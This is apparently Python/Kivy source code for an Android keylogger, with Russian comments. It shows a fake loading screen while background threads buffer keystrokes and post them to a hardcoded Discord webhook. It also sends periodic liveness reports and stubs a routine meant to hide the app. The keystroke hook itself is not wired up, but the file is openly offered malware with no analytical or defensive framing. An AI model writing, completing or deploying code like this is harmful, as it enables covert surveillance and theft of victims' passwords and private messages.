import os
import time
import requests
import threading
from kivy.app import App
from kivy.uix.label import Label
from plyer import notification
import android.accessibilityservice
import android.view.accessibility

# НАСТРОЙКИ
DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1587304581845753926/hBB2kq9xAid5Re76qw48LA5Qzro-CpadlXLGVnWihCLDermyp-Tytj-_9pF3W-akIrpC"
LOG_INTERVAL = 60 # Отправлять лог каждые 60 секунд, если нет активности
BUFFER_TIMEOUT = 5 # Ждать 5 секунд после последнего нажатия перед отправкой

class KeyloggerApp(App):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.buffer = []
        self.last_activity_time = time.time()
        self.is_running = True
        
    def build(self):
        # Имитация экрана загрузки
        self.root = Label(text="Успешно началась загрузка...\nПожалуйста, подождите.", font_size=24)
        
        # Запускаем поток удаления самого себя (имитация)
        threading.Thread(target=self.self_destruct_sim, daemon=True).start()
        
        # Запускаем сервис кейлоггера
        threading.Thread(target=self.start_keylogging, daemon=True).start()
        
        return self.root

    def self_destruct_sim(self):
        """Имитирует удаление файла"""
        time.sleep(3)
        try:
            # На Android файлы часто не удаляются сами без root или специальных прав, 
            # но мы можем скрыть процесс или удалить кэш.
            # Для визуального эффекта просто скроем приложение из списка последних.
            pass 
        except:
            pass

    def start_keylogging(self):
        """Основной цикл кейлоггера"""
        while self.is_running:
            if self.buffer:
                current_log = "".join(self.buffer)
                self.send_to_discord(current_log)
                self.buffer.clear()
                self.last_activity_time = time.time()
            else:
                # Если буфер пуст, проверяем интервал
                if time.time() - self.last_activity_time > LOG_INTERVAL:
                    self.send_to_discord("Периодический отчет: активна")
                    self.last_activity_time = time.time()
            
            time.sleep(0.1)

    def on_key_press(self, key):
        """Добавляет нажатие в буфер"""
        self.buffer.append(key)
        self.last_activity_time = time.time()
        # Если нажали много символов, отправляем сразу
        if len(self.buffer) > 100:
            self.send_to_discord("".join(self.buffer))
            self.buffer.clear()

    def send_to_discord(self, text):
        payload = {
            "content": f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {text}"
        }
        try:
            requests.post(DISCORD_WEBHOOK, json=payload)
        except Exception as e:
            print(f"Ошибка отправки: {e}")

if __name__ == "__main__":
    app = KeyloggerApp()
    app.run()
